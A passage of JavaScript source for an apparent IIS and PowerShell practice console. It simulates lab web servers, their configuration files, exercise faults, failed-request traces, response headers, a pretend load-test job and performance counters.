    '    <httpProtocol>', '      <customHeaders>', '        <add name="X-Powered-By" value="ASP.NET" />', '      </customHeaders>', '    </httpProtocol>',
    '    <security>', '      <authentication>', '        <anonymousAuthentication enabled="true" userName="IUSR" />', '        <windowsAuthentication enabled="false" />', '      </authentication>', '    </security>',
    '  </system.webServer>', '</configuration>'].join('\r\n') + '\r\n';
  var W5_LEGACY_WC = ['<?xml version="1.0" encoding="utf-8"?>', '<!-- Legacy reports, moved from the old server. Owner: the LabApp team. -->', '<configuration>', '  <system.webServer>', '    <modules>',
    '      <add name="LegacyAudit" type="Lab.Legacy.AuditModule, Lab.Legacy" preCondition="managedHandler" />', '    </modules>', '  </system.webServer>',
    '  <appSettings>', '    <add key="AuditFolder" value="D:\\LegacyAudit" />', '  </appSettings>', '</configuration>'].join('\r\n') + '\r\n';
  var W5_SHOP_WC = ['<?xml version="1.0" encoding="utf-8"?>', '<configuration>', '  <system.webServer>', '    <defaultDocument>', '      <files>', '        <add value="index.html" />', '      </files>', '    </defaultDocument>', '  </system.webServer>', '</configuration>'].join('\r\n') + '\r\n';
  var W5_PSD_LABAPP = ['# LabApp\'s IIS settings, the same on every web server.', '# Change this file (and the ticket), then run the apply script. Never change one server by hand.', '@{',
    "    Servers  = @('LAB-WEB01', 'LAB-WEB02')", '', '    AppPools = @(', '        @{', "            Name                  = 'LabAppPool'", "            ManagedRuntimeVersion = 'v4.0'", "            StartMode             = 'AlwaysRunning'",
    "            IdleTimeout           = '00:00:00'", "            RecycleTime           = '00:00:00'", '        }', '    )', '', '    Sites    = @(', '        @{', "            Name         = 'LabApp'", "            PhysicalPath = 'C:\\inetpub\\LabApp'", "            AppPool      = 'LabAppPool'", "            HttpPort     = 8080", '        }', '    )', '}'].join('\r\n') + '\r\n';
  var W5_PSD_SHOP = ['# LabShop 1.0: the new app for both web servers (ticket: new LabShop site).', '@{', "    Servers     = @('LAB-WEB01', 'LAB-WEB02')", "    Package     = 'C:\\Lab\\Deploy\\LabShop-1.0'", '', '    AppPool     = @{',
    "        Name                  = 'LabShopPool'", "        ManagedRuntimeVersion = ''", "        StartMode             = 'AlwaysRunning'", "        IdleTimeout           = '00:00:00'", '    }', '', '    Site        = @{', "        Name         = 'LabShop'",
    "        PhysicalPath = 'C:\\inetpub\\LabShop'", '        HttpsPort    = 8443', '    }', '', '    # Each server has its own certificate, by thumbprint.', '    Certificates = @{', "        'LAB-WEB01' = '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D'",
    "        'LAB-WEB02' = '2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D5E'", '    }', '}'].join('\r\n') + '\r\n';
  var W5_LOAD = ['<#', '    Lab load test: 40 pretend users open the LabApp reports export on LAB-WEB01 for five minutes.', '    It runs as a background job called TestLoad. Collect counters while it runs.',
    '    (In the practice console the job only pretends to send requests.)', '#>', 'param([string]$ComputerName = \'LAB-WEB01\')', '', "Start-Job -Name TestLoad -ArgumentList $ComputerName -ScriptBlock {", '    param($Server)',
    '    $end = (Get-Date).AddMinutes(5)', '    while ((Get-Date) -lt $end) {', '        1..40 | ForEach-Object { Invoke-WebRequest -Uri "http://$($Server):8080/reports/export" -UseBasicParsing | Out-Null }', '    }', '}'].join('\r\n') + '\r\n';
  var _makeFsW5 = makeFs;
  makeFs = function () {
    var fs = _makeFsW5();
    function dir(p, age) { if (!fs[p.toLowerCase()]) fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(300, 9) }; }
    function file(p, content, age, size) { var d = daysAgo(age === undefined ? 1 : age, 11); fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: d, ctime: d, size: size }; }
    // The Default Web Site's legacy reports folder and style sheets, on both web servers.
    ['C:', '\\\\LAB-WEB02\\C$'].forEach(function (r) {
      dir(r + '\\inetpub\\wwwroot', 300); dir(r + '\\inetpub\\wwwroot\\legacy', 6); dir(r + '\\inetpub\\wwwroot\\bin', 6); dir(r + '\\inetpub\\wwwroot\\styles', 40);
      file(r + '\\inetpub\\wwwroot\\legacy\\web.config', W5_LEGACY_WC, 6);
      file(r + '\\inetpub\\wwwroot\\legacy\\report.aspx', '<%@ Page Language="C#" Inherits="Lab.Legacy.ReportPage" %>\r\n<!-- Legacy monthly report, moved from the old server. -->\r\n', 6);
      file(r + '\\inetpub\\wwwroot\\bin\\Lab.Legacy.dll', 'MZ Lab.Legacy 1.3.0 (binary)', 6, 48640);
      file(r + '\\inetpub\\wwwroot\\styles\\site.css', 'body { font-family: Segoe UI, sans-serif; margin: 2em; }\r\n/* ... the full intranet style sheet ... */\r\n', 40, 48210);
      file(r + '\\inetpub\\wwwroot\\styles\\print.css', '@media print { nav { display: none; } }\r\n', 40, 912);
    });
    // LAB-WEB03: a clean server, IIS installed and nothing else.
    var r3 = '\\\\LAB-WEB03\\C$';
    ['', '\\inetpub', '\\inetpub\\wwwroot', '\\inetpub\\logs', '\\inetpub\\logs\\LogFiles', '\\inetpub\\history', '\\Windows', '\\Windows\\System32', '\\Windows\\System32\\inetsrv', '\\Windows\\System32\\inetsrv\\config', '\\Windows\\System32\\inetsrv\\backup', '\\Lab'].forEach(function (d) { dir(r3 + d, 2); });
    file(r3 + '\\inetpub\\wwwroot\\iisstart.htm', '<!DOCTYPE html><html><head><title>IIS Windows Server</title></head><body><img src="iisstart.png" alt="IIS"></body></html>\r\n', 2);
    file(r3 + '\\Windows\\System32\\inetsrv\\config\\applicationHost.config', W5_APPHOST3, 2);
    file(r3 + '\\Lab\\README.txt', 'LAB-WEB03: a fresh Windows Server 2022 build with the Web Server (IIS) role installed. Nothing else is set up yet.\r\n', 2);
    ['C:', '\\\\LAB-WEB02\\C$'].forEach(function (r) { dir(r + '\\Windows\\System32\\inetsrv\\backup', 30); });
    // LAB-WEB02's server-level default documents: someone added index.html by hand a while ago.
    var a2 = fs['\\\\lab-web02\\c$\\windows\\system32\\inetsrv\\config\\applicationhost.config'];
    if (a2 && a2.content.indexOf('<defaultDocument>') < 0) a2.content = a2.content.replace('  <system.webServer>\r\n', '  <system.webServer>\r\n    <defaultDocument>\r\n      <files>\r\n        <add value="index.html" />\r\n      </files>\r\n    </defaultDocument>\r\n');
    // Scripts, data files and the LabShop package.
    dir('C:\\Lab\\IIS', 3);
    file('C:\\Lab\\Scripts\\Start-TestLoad.ps1', W5_LOAD, 2);
    file('C:\\Lab\\IIS\\LabApp.psd1', W5_PSD_LABAPP, 2);
    file('C:\\Lab\\IIS\\LabShop.psd1', W5_PSD_SHOP, 1);
    dir('C:\\Lab\\Deploy\\LabShop-1.0', 1); dir('C:\\Lab\\Deploy\\LabShop-1.0\\css', 1);
    [['index.html', '<!DOCTYPE html><html><head><title>LabShop</title><link rel="stylesheet" href="css/shop.css"></head><body><h1>LabShop 1.0</h1><p>Lab parts and supplies.</p></body></html>\r\n', 1840],
      ['web.config', W5_SHOP_WC, 290], ['css\\shop.css', 'body { font-family: Segoe UI, sans-serif; }\r\n', 9310],
      ['health.txt', 'LabShop 1.0 OK\r\n', 16], ['Release-notes.txt', 'LabShop 1.0: first release. Static site, no .NET code (the app pool needs no CLR).\r\n', 120]].forEach(function (f) { file('C:\\Lab\\Deploy\\LabShop-1.0\\' + f[0], f[1], 1, f[2]); });
    return fs;
  };
  // LAB-WEB03's IIS, certificates, services and features.
  var _iisW5 = Session.prototype.iis;
  Session.prototype.iis = function (h) {
    this._iis = this._iis || {};
    if (h === 'LAB-WEB03' && !this._iis[h]) this._iis[h] = { sites: [{ Name: 'Default Web Site', ID: 1, State: 'Started', PhysicalPath: '%SystemDrive%\\inetpub\\wwwroot', pool: 'DefaultAppPool', logDir: 'W3SVC1', bindings: [{ protocol: 'http', bindingInformation: '*:80:', sslFlags: 0, certificateHash: '', certificateStoreName: '' }] }],
      pools: [{ Name: 'DefaultAppPool', State: 'Started', ManagedRuntimeVersion: 'v4.0', ManagedPipelineMode: 'Integrated', StartMode: 'OnDemand' }] };
    return _iisW5.call(this, h);
  };
  var _certsW5 = Object.getOwnPropertyDescriptor(Session.prototype, 'certs');
  Object.defineProperty(Session.prototype, 'certs', { configurable: true,
    get: function () { var c = this.vars ? toStr(this.vars['env:computername'] || '').toUpperCase().split('.')[0] : ''; if (c === 'LAB-WEB03') { this._w5certs = this._w5certs || []; return this._w5certs; } return _certsW5.get.call(this); },
    set: function (v) { _certsW5.set.call(this, v); } });
  var _svcW5 = Object.getOwnPropertyDescriptor(Session.prototype, 'services');
  Object.defineProperty(Session.prototype, 'services', { configurable: true,
    get: function () {
      var list = _svcW5.get.call(this), h = curHost(this);
      if (h === 'LAB-WEB03' && !list.__w5) { list = list.filter(function (s) { return !/^(MSSQLSERVER|SQLSERVERAGENT|LabAgent)$/i.test(s.Name); }); list.__w5 = true; this._hostSvc[h] = list; }
      if (h === 'LAB-SQL01' && !list.some(function (s) { return s.Name === 'MSSQL$TOOLS'; })) {
        list.push({ __type: 'Service', Status: 'Running', Name: 'MSSQL$TOOLS', DisplayName: 'SQL Server (TOOLS)', StartType: 'Automatic', ServiceName: 'MSSQL$TOOLS', MachineName: h, CanStop: true },
          { __type: 'Service', Status: 'Running', Name: 'SQLAgent$TOOLS', DisplayName: 'SQL Server Agent (TOOLS)', StartType: 'Automatic', ServiceName: 'SQLAgent$TOOLS', MachineName: h, CanStop: true });
      }
      return list;
    },
    set: function (v) { _svcW5.set.call(this, v); } });
  (function () {
    var at = 0; FEATURES.forEach(function (f, i) { if (f[2] === 'Web-Security') at = i; });
    if (at) FEATURES.splice(at, 0, [2, 'Performance', 'Web-Performance', 'IIS-Performance'], [3, 'Static Content Compression', 'Web-Stat-Compression', 'IIS-HttpCompressionStatic'], [3, 'Dynamic Content Compression', 'Web-Dyn-Compression', 'IIS-HttpCompressionDynamic']);
  })();
  var _featW5 = Session.prototype.featureSet;
  Session.prototype.featureSet = function (h) {
    var had = this._feats && this._feats[h], set = _featW5.call(this, h);
    if (!had) {
      if (h === 'LAB-WEB03') WEB_FEATS.forEach(function (n) { set[n.toLowerCase()] = true; });
      if (/^LAB-WEB0[123]$/.test(h)) { set['web-performance'] = true; set['web-stat-compression'] = true; }
    }
    return set;
  };

  // ---- Failed Request Tracing ----
  function w5Attr(el, n) { return el ? i3Attr(el, n) : undefined; }
  function w5StatusMatch(spec, status, sub) {
    return String(spec || '').split(',').some(function (p) {
      p = p.trim(); if (!p) return false;
      var r = /^(\d{3})(?:\.(\d+))?(?:-(\d{3}))?$/.exec(p); if (!r) return false;
      if (r[3]) return status >= Number(r[1]) && status <= Number(r[3]);
      return status === Number(r[1]) && (r[2] === undefined || Number(r[2]) === sub);
    });
  }
  function w5Xe(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'); }
  // Writes a trace when the site has tracing on and a rule matches. Returns the file, or null.
  Session.prototype.w5Freb = function (h, site, url, status, sub, timeTaken, steps) {
    var self = this, loc = site.Name, on = i3Bool(i3Effective(this, h, '', "system.applicationHost/sites/site[@name='" + site.Name + "']/traceFailedRequestsLogging", 'enabled').value) === 'True';
    if (!on) on = i3Bool(i3Effective(this, h, '', 'system.applicationHost/sites/siteDefaults/traceFailedRequestsLogging', 'enabled').value) === 'True';
    if (!on) return null;
    var urlPath = url.replace(/^https?:\/\/[^\/]+/i, '') || '/', rules = i3Collection(this, h, loc, 'system.webServer/tracing/traceFailedRequests');
    var hit = rules.filter(function (r) {
      var p = i3Attr(r, 'path') || '*', fd = i3Kid(r, { name: 'failureDefinitions' }), codes = w5Attr(fd, 'statusCodes'), tt = w5Attr(fd, 'timeTaken');
      var pathOk = p === '*' || new RegExp('^' + p.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$', 'i').test(urlPath.split('/').pop()) || new RegExp('^' + p.replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$', 'i').test(urlPath);
      var ttMs = 0; if (tt) { var tm = /^(\d+):(\d+):(\d+)$/.exec(tt); if (tm) ttMs = ((+tm[1]) * 3600 + (+tm[2]) * 60 + (+tm[3])) * 1000; }
      return pathOk && ((codes && w5StatusMatch(codes, status, sub)) || (ttMs > 0 && timeTaken >= ttMs));
    })[0];
    if (!hit) return null;
    var dirAttr = i3Effective(this, h, '', "system.applicationHost/sites/site[@name='" + site.Name + "']/traceFailedRequestsLogging", 'directory').value || '%SystemDrive%\\inetpub\\logs\\FailedReqLogFiles';
    var folder = w5Root(h) + dirAttr.replace(/^%SystemDrive%/i, '').replace(/^[A-Za-z]:/, '') + '\\W3SVC' + site.ID;
    w5Dir(this, folder);
    if (!this.fs[(folder + '\\freb.xsl').toLowerCase()]) this.writeFile(folder + '\\freb.xsl', '<?xml version="1.0"?>\r\n<!-- The style sheet that turns a trace into a readable page in a browser. -->\r\n<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform"/>\r\n');
    var n = Object.keys(this.fs).filter(function (k) { return k.indexOf(folder.toLowerCase() + '\\fr') === 0 && /\.xml$/.test(k); }).length + 1;
    var name = 'fr' + ('00000' + n).slice(-6) + '.xml', now = new Date(), act = '{' + newGuidW5() + '}', pid = h === 'LAB-WEB02' ? 5120 : 4412;
    var ev = function (opcode, data, level) {
      return [' <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">', '  <System>', '   <Provider Name="WWW Server" Guid="{3A2A4E84-4C21-4981-AE10-3FDA0D9B0F83}"/>', '   <EventID>0</EventID>', '   <Version>1</Version>', '   <Level>' + (level || 4) + '</Level>',
        '   <TimeCreated SystemTime="' + now.toISOString() + '"/>', '   <Correlation ActivityID="' + act + '"/>', '   <Execution ProcessID="' + pid + '" ThreadID="5104"/>', '   <Computer>' + h + '</Computer>', '  </System>', '  <EventData>']
        .concat(Object.keys(data).map(function (k) { return '   <Data Name="' + k + '">' + w5Xe(data[k]) + '</Data>'; }))
        .concat(['  </EventData>', '  <RenderingInfo Culture="en-US">', '   <Opcode>' + opcode + '</Opcode>', '  </RenderingInfo>', ' </Event>']).join('\r\n');
    };
    var events = [ev('GENERAL_REQUEST_START', { SiteId: site.ID, AppPoolId: site.pool, RequestURL: url, RequestVerb: 'GET' })];
    steps.forEach(function (s) { events.push(ev(s[0], s[1], s[2])); });
    events.push(ev('GENERAL_REQUEST_END', { BytesSent: 1208, BytesReceived: 412, HttpStatus: status, HttpSubStatus: sub }));
    var text = ['<?xml version="1.0" encoding="UTF-8"?>', "<?xml-stylesheet type='text/xsl' href='freb.xsl'?>", '<!-- saved from url=(0014)about:internet -->',
      '<failedRequest url="' + w5Xe(url) + '" siteId="' + site.ID + '" appPoolId="' + site.pool + '" processId="' + pid + '" verb="GET" authenticationType="anonymous" activityId="' + act + '" failureReason="STATUS_CODE" statusCode="' + status + '.' + sub + '" triggerStatusCode="' + status + '" timeTaken="' + timeTaken + '" xmlns:freb="http://schemas.microsoft.com/win/2006/06/iis/freb">']
      .concat(events, ['</failedRequest>']).join('\r\n') + '\r\n';
    this.writeFile(folder + '\\' + name, text);
    return folder + '\\' + name;
  };
  function newGuidW5() { var s = ''; for (var i = 0; i < 32; i++) s += '0123456789ABCDEF'.charAt(Math.floor(Math.random() * 16)); return s.substr(0, 8) + '-' + s.substr(8, 4) + '-' + s.substr(12, 4) + '-' + s.substr(16, 4) + '-' + s.substr(20); }
  function w5Mod(name, note) { return ['NOTIFY_MODULE_START', { ModuleName: name, Notification: note, fIsPostNotification: 'false' }]; }
  function w5ModEnd(name, note) { return ['NOTIFY_MODULE_END', { ModuleName: name, Notification: note, fIsPostNotificationEvent: 'false', NotificationStatus: 'NOTIFICATION_CONTINUE' }]; }
  function w5SiteFor(session, h, scheme, port) {
    var st = session.iis(h), site = null;
    if (!st) return null;
    st.sites.forEach(function (s) { s.bindings.forEach(function (bd) { var p = bd.bindingInformation.split(':'); if (bd.protocol === scheme && Number(p[1]) === port && (!p[2] || p[2].split('.')[0] === h.toLowerCase())) site = { s: s, bd: bd }; }); });
    return site;
  }
  function w5FileOn(session, h, p) { return withHost(session, h, function () { return session.node(p); }); }
  var _siteLikeW5 = siteLike;
  siteLike = function (uri) { return /^https?:\/\/lab-web03(\.lab\.local)?([:\/?]|$)/i.test(uri) || _siteLikeW5(uri); };
  var _siteResponseW5 = siteResponse;
  siteResponse = function (session, cmdName, uri) {
    var m = /^(https?):\/\/(lab-web0[123])(\.lab\.local)?(:\d+)?(\/[^?#]*)?/i.exec(uri);
    if (!m) return _siteResponseW5(session, cmdName, uri);
    var h = m[2].toUpperCase(), scheme = m[1].toLowerCase(), port = m[4] ? Number(m[4].substr(1)) : (scheme === 'https' ? 443 : 80), path = m[5] || '/', root = w5Root(h);
    var found = w5SiteFor(session, h, scheme, port);
    // The legacy report page in LabApp: a module that writes to a folder that isn't there.
    if (found && found.s.Name === 'Default Web Site' && /^\/legacy\/report\.aspx$/i.test(path)) {
      var pool = findPool(session.iis(h), found.s.pool);
      if (found.s.State !== 'Started') throw new PSError(cmdName + ' : Unable to connect to the remote server');
      if (pool.State !== 'Started') throw new PSError(cmdName + ' : The remote server returned an error: (503) Server Unavailable.');
      var fixed = h === COMPUTER ? !!session.fs['d:\\legacyaudit'] : !!(session.fs['\\\\' + h.toLowerCase() + '\\d$\\legacyaudit'] || session.fs['d:\\legacyaudit']);
      if (!fixed) {
        var url = scheme + '://' + m[2].toLowerCase() + (m[3] || '') + (m[4] || '') + path, day = fmtDate(new Date(), 'yyyyMMdd');
        session.w5Freb(h, found.s, url, 500, 0, 47, [w5Mod('RequestFilteringModule', 'BEGIN_REQUEST'), w5ModEnd('RequestFilteringModule', 'BEGIN_REQUEST'), w5Mod('LegacyAudit', 'BEGIN_REQUEST'),
          ['MODULE_SET_RESPONSE_ERROR_STATUS', { ModuleName: 'LegacyAudit', Notification: 'BEGIN_REQUEST', HttpStatus: 500, HttpReason: 'Internal Server Error', HttpSubStatus: 0, ErrorCode: 'The operation completed successfully. (0x0)', ConfigExceptionInfo: '' }, 3],
          w5ModEnd('LegacyAudit', 'BEGIN_REQUEST')]);
        session.addEvent(h, 'Application', 'Warning', 'ASP.NET 4.0.30319.0', 1309, ['Event code: 3005', 'Event message: An unhandled exception has occurred.', 'Application domain: /LM/W3SVC/1/ROOT', '',
          'Exception information:', '    Exception type: DirectoryNotFoundException', "    Exception message: Could not find a part of the path 'D:\\LegacyAudit\\audit-" + day + ".log'.", '   at Lab.Legacy.AuditModule.OnBeginRequest(Object sender, EventArgs e)', '',
          'Request information:', '    Request URL: ' + url, '    Request path: /legacy/report.aspx', '    Is authenticated: False', '    Thread account name: IIS APPPOOL\\' + found.s.pool].join('\r\n'));
        throw new PSError(cmdName + ' : The remote server returned an error: (500) Internal Server Error.');
      }
      return { status: 200, text: '<!DOCTYPE html><html><head><title>Legacy report</title></head><body><h1>Monthly report (legacy)</h1></body></html>', html: true };
    }
    if (found && !/^(LabApp|Default Web Site)$/i.test(found.s.Name) || h === 'LAB-WEB03') {
      if (!found) throw new PSError(cmdName + ' : Unable to connect to the remote server');
      var s = found.s, st = session.iis(h), p2 = findPool(st, s.pool);
      if (s.State !== 'Started') throw new PSError(cmdName + ' : Unable to connect to the remote server');
      if (scheme === 'https' && !found.bd.certificateHash) throw new PSError(cmdName + ' : The underlying connection was closed: An unexpected error occurred on a send. (The https binding on ' + h + ' port ' + port + ' has no certificate.)');
      if (!p2 || p2.State !== 'Started') throw new PSError(cmdName + ' : The remote server returned an error: (503) Server Unavailable.');
      if (s.Name === 'LabApp' && h === 'LAB-WEB03') {
        var aps = w5FileOn(session, h, 'C:\\inetpub\\LabApp\\appsettings.json');
        if (!aps) throw new PSError(cmdName + ' : The remote server returned an error: (500) Internal Server Error. (No appsettings.json in the site folder: the app can\'t start.)');
      }
      var phys = s.PhysicalPath.replace(/^%SystemDrive%/i, 'C:'), rel = decodeURIComponent(path).replace(/\//g, '\\').replace(/\\$/, '');
      var wc = w5FileOn(session, h, phys + '\\web.config');
      if (wc && /<add value="index\.html"/i.test(wc.content) && !/<remove value="index\.html"|<clear\s*\/>/i.test(wc.content)) {
        var ah = w5FileOn(session, h, 'C:\\Windows\\System32\\inetsrv\\config\\applicationHost.config');
        var serverHas = ah && /<defaultDocument>[^]*?<add value="index\.html"[^]*?<\/defaultDocument>/i.test(ah.content.split('<location')[0]);
        if (serverHas) {
          var line = wc.content.split(/\r?\n/).findIndex(function (l) { return /<add value="index\.html"/i.test(l); }) + 1;
          session.w5Freb(h, s, scheme + '://' + m[2].toLowerCase() + (m[3] || '') + (m[4] || '') + path, 500, 19, 15, [['MODULE_SET_RESPONSE_ERROR_STATUS', { ModuleName: 'IIS Web Core', Notification: 'BEGIN_REQUEST', HttpStatus: 500, HttpReason: 'Internal Server Error', HttpSubStatus: 19,
            ErrorCode: 'Cannot create a file when that file already exists. (0x800700b7)', ConfigExceptionInfo: '\\\\?\\' + phys + '\\web.config ( ' + line + ") :Cannot add duplicate collection entry of type 'add' with unique key attribute 'value' set to 'index.html'" }, 3]]);
          throw new PSError(cmdName + ' : The remote server returned an error: (500) Internal Server Error.');
        }
      }
      var target = rel ? phys + rel : phys + '\\index.html', f = w5FileOn(session, h, target);
      if (f && f.type === 'dir') f = w5FileOn(session, h, target + '\\index.html');
      if (!f || f.type !== 'file') {
        if (!rel && s.Name === 'Default Web Site') return { status: 200, text: '<!DOCTYPE html><html><head><title>IIS Windows Server</title></head><body><img src="iisstart.png" alt="IIS"></body></html>', html: true };
        throw new PSError(cmdName + ' : The remote server returned an error: (404) Not Found.');
      }
      return { status: 200, text: f.content, html: true, __w5site: s.Name };
    }
    return _siteResponseW5(session, cmdName, uri);
  };
  // Headers: compression, client caching, and a site's own custom headers.
  var _iwrW5 = COMMANDS['invoke-webrequest'].impl;
  COMMANDS['invoke-webrequest'].impl = function (b, input, ctx) {
    var uri = toStr(b.get('Uri', 0)), r = _iwrW5.call(this, b, input, ctx), m = /^(https?):\/\/(lab-web0[123])(\.lab\.local)?(:(\d+))?(\/[^?#]*)?/i.exec(uri);
    if (!m || !r || r.__type !== 'WebResponse' || !r.Headers) return r;
    var h = m[2].toUpperCase(), scheme = m[1].toLowerCase(), port = m[5] ? Number(m[5]) : (scheme === 'https' ? 443 : 80), path = m[6] || '/', self = this;
    var found = w5SiteFor(this, h, scheme, port); if (!found) return r;
    var s = found.s, loc = s.Name + (path.replace(/\/[^\/]*$/, '') || ''), headers = r.Headers, set = function (k, v) { headers.__data[k.toLowerCase()] = v; headers.__keys[k.toLowerCase()] = k; };
    if (s.Name !== 'LabApp') {
      i3Collection(this, h, s.Name, 'system.webServer/httpProtocol/customHeaders').forEach(function (c) { set(i3Attr(c, 'name'), i3Attr(c, 'value')); });
      if (i3Bool(i3Effective(this, h, s.Name, 'system.webServer/security/requestFiltering', 'removeServerHeader').value) === 'True') { delete headers.__data.server; delete headers.__keys.server; }
    }
    var phys = s.PhysicalPath.replace(/^%SystemDrive%/i, 'C:'), rel = decodeURIComponent(path).replace(/\//g, '\\'), isStatic = /\.[a-z0-9]+$/i.test(path);
    var f = isStatic ? w5FileOn(this, h, phys + rel) : null, size = f ? (f.size || (f.content || '').length) : (r.RawContentLength || 0);
    var rh = b.get('Headers'), accept = '';
    if (rh && rh.__data) Object.keys(rh.__data).forEach(function (k) { if (k.toLowerCase() === 'accept-encoding') accept = toStr(rh.__data[k]); });
    var feats = this.featureSet(h);
    if (/gzip/i.test(accept)) {
      var stOn = i3Bool(i3Effective(this, h, loc, 'system.webServer/urlCompression', 'doStaticCompression').value) !== 'False', dynOn = i3Bool(i3Effective(this, h, loc, 'system.webServer/urlCompression', 'doDynamicCompression').value) !== 'False';
      if (isStatic && f && stOn && feats['web-stat-compression'] && size >= 2700 && /\.(css|js|html?|txt|svg|json|xml)$/i.test(path)) { set('Content-Encoding', 'gzip'); set('Vary', 'Accept-Encoding'); }
      if (!isStatic && dynOn && feats['web-dyn-compression']) { set('Content-Encoding', 'gzip'); set('Vary', 'Accept-Encoding'); }
    }
    if (isStatic && f) {
      var mode = i3Effective(this, h, loc, 'system.webServer/staticContent/clientCache', 'cacheControlMode').value, age = i3Effective(this, h, loc, 'system.webServer/staticContent/clientCache', 'cacheControlMaxAge').value;
      if (/^usemaxage$/i.test(toStr(mode))) { var am = /^(?:(\d+)\.)?(\d+):(\d+):(\d+)$/.exec(toStr(age) || '1.00:00:00'); if (am) set('Cache-Control', 'max-age=' + ((+(am[1] || 0)) * 86400 + (+am[2]) * 3600 + (+am[3]) * 60 + (+am[4]))); }
      if (/^disablecache$/i.test(toStr(mode))) set('Cache-Control', 'no-cache');
    }
    return r;
  };
  I3_DEFAULTS['system.webserver/urlcompression'] = I3_DEFAULTS['system.webserver/urlcompression'] || { doStaticCompression: 'true', doDynamicCompression: 'true', dynamicCompressionBeforeCache: 'false' };
  I3_DEFAULTS['system.webserver/staticcontent/clientcache'] = I3_DEFAULTS['system.webserver/staticcontent/clientcache'] || { cacheControlMode: 'NoControl', cacheControlMaxAge: '1.00:00:00' };
  I3_DEFAULTS['system.webserver/httpcompression'] = I3_DEFAULTS['system.webserver/httpcompression'] || { minFileSizeForComp: '2700', staticCompressionDisableCpuUsage: '100', dynamicCompressionDisableCpuUsage: '90', directory: '%SystemDrive%\\inetpub\\temp\\IIS Temporary Compressed Files' };
  I3_DEFAULTS['system.applicationhost/sites/sitedefaults/tracefailedrequestslogging'] = I3_DEFAULTS['system.applicationhost/sites/sitedefaults/tracefailedrequestslogging'] || { enabled: 'false', directory: '%SystemDrive%\\inetpub\\logs\\FailedReqLogFiles', maxLogFiles: '50' };

  // New-Website -Ssl makes the first binding https.
  x4Wrap('new-website', function (orig, b, input, ctx) {
    var r = orig.call(this, b, input, ctx);
    if (b.sw('Ssl') && r && r.__site) { var bd = r.__site.bindings[0]; bd.protocol = 'https'; bd.sslFlags = b.has('SslFlags') ? Number(b.get('SslFlags')) : 0; r.Bindings = r.__site.bindings.map(bindText); }
    return r;
  });
  def('Remove-Website', 'Deletes an IIS site (the older WebAdministration module). Its files stay on disk.', function (b) {
    var self = this, n = toStr(b.get('Name', 0));
    var st = iisOf(this, 'Remove-Website'); findSite(st, n, 'Remove-Website');
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Remove-Website" on target "' + n + '".'); return []; }
    st.sites = st.sites.filter(function (s) { return s.Name.toLowerCase() !== n.toLowerCase(); }); return [];
  });

  // ---- Performance counters ----
  // A load test is a job called TestLoad: it shows as running for five pretend minutes.
  x4Wrap('start-job', function (orig, b, input, ctx) {
    if (!/^testload$/i.test(toStr(b.get('Name') || ''))) return orig.call(this, b, input, ctx);
    var sb = this.runSub("{ 'Test load finished: 11842 requests to /reports/export in 5 minutes, 37 timed out.' }")[0], b2 = Object.create(b);
    b2.get = function (n, p) { return /^scriptblock$/i.test(n) || (p === 0 && !b.has('ScriptBlock')) ? sb : /^argumentlist$/i.test(n) ? undefined : b.get(n, p); };
    b2.has = function (n) { return /^scriptblock$/i.test(n) ? true : /^argumentlist$/i.test(n) ? false : b.has(n); };
    var job = orig.call(this, b2, input, ctx);
    if (job) { job.__endAt = (this._simMs || 0) + 300000; job.__w5load = (toArr(b.get('ArgumentList') || [])[0] ? toStr(toArr(b.get('ArgumentList'))[0]) : 'LAB-WEB01').toUpperCase(); }
    return job;
  });
  Session.prototype.w5Loading = function (h) {
    var now = this._simMs || 0;
    return this.jobs().some(function (j) { return j.__w5load === h && j.State === 'Running' && j.__endAt > now; });
  };
  var W5_SETS = {
    'processor': { d: 'The Processor performance object consists of counters that measure aspects of processor activity.', inst: ['_Total', '0', '1', '2', '3'], c: ['% Processor Time', '% Privileged Time', '% User Time', 'Interrupts/sec'] },
    'memory': { d: 'The Memory performance object consists of counters that describe the behavior of physical and virtual memory on the computer.', c: ['Available MBytes', 'Pages/sec', 'Committed Bytes', '% Committed Bytes In Use'] },
    'system': { d: 'The System performance object consists of counters that apply to more than one instance of a component processors on the computer.', c: ['Processor Queue Length', 'Context Switches/sec', 'System Up Time'] },
    'logicaldisk': { d: 'The Logical Disk performance object consists of counters that monitor logical partitions of a hard or fixed disk drives.', inst: ['_Total', 'C:', 'D:'], c: ['% Free Space', 'Free Megabytes', 'Avg. Disk sec/Read', 'Avg. Disk sec/Write', 'Current Disk Queue Length'] },
    'web service': { web: true, d: 'The Web Service object includes counters specific to the World Wide Web Publishing Service.', c: ['Current Connections', 'Total Method Requests/sec', 'Get Requests/sec', 'Bytes Sent/sec', 'Service Uptime'] },
    'w3svc_w3wp': { web: true, d: 'Counters for the worker processes of the World Wide Web Publishing Service, one instance per application pool.', c: ['Active Requests', 'Requests / Sec', 'Total HTTP Requests Served', 'Active Threads Count'] },
    'http service request queues': { web: true, d: 'Counters for the HTTP.sys request queue of each application pool.', c: ['CurrentQueueSize', 'MaxQueueItemAge', 'RejectedRequests', 'ArrivalRate'] },
    'asp.net': { web: true, d: 'ASP.NET global performance counters.', c: ['Requests Queued', 'Requests Current', 'Request Execution Time', 'Requests Rejected', 'Request Wait Time', 'Application Restarts'] },
    'asp.net applications': { web: true, d: 'ASP.NET application performance counters.', inst: ['__Total__', '_LM_W3SVC_2_ROOT'], c: ['Requests/Sec', 'Requests Executing', 'Errors Total/Sec', 'Requests In Application Queue'] },
    'sqlserver:general statistics': { sql: true, d: 'Server General Statistics.', c: ['User Connections', 'Processes blocked', 'Logins/sec'] },
    'sqlserver:sql statistics': { sql: true, d: 'Collection of SQL Server statistics.', c: ['Batch Requests/sec', 'SQL Compilations/sec'] },
    'sqlserver:buffer manager': { sql: true, d: 'Statistics related to SQL Server\'s buffer manager.', c: ['Page life expectancy', 'Buffer cache hit ratio'] }
  };
